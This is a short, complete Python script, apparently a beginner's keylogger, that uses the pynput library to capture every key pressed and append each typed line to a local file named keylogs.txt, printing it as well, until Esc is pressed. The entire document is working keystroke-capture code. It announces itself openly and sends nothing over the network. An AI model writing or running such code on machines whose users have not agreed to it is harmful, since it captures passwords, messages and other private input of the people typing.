from pynput import keyboard

log = []

def on_press(key):
    try:
        log.append(key.char)
    except AttributeError:
        log.append(f'[{key}]')

def on_release(key):
    if key == keyboard.Key.enter:
        with open("keylogs.txt", "a") as f:
            f.write("".join(log) + "\n")
        print("".join(log))  # Show in console
        log.clear()  # Reset log after each Enter
    elif key == keyboard.Key.esc:
        print("Logging stopped.")
        return False

print("🔒 Keylogger running... Press ESC to stop.\n")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
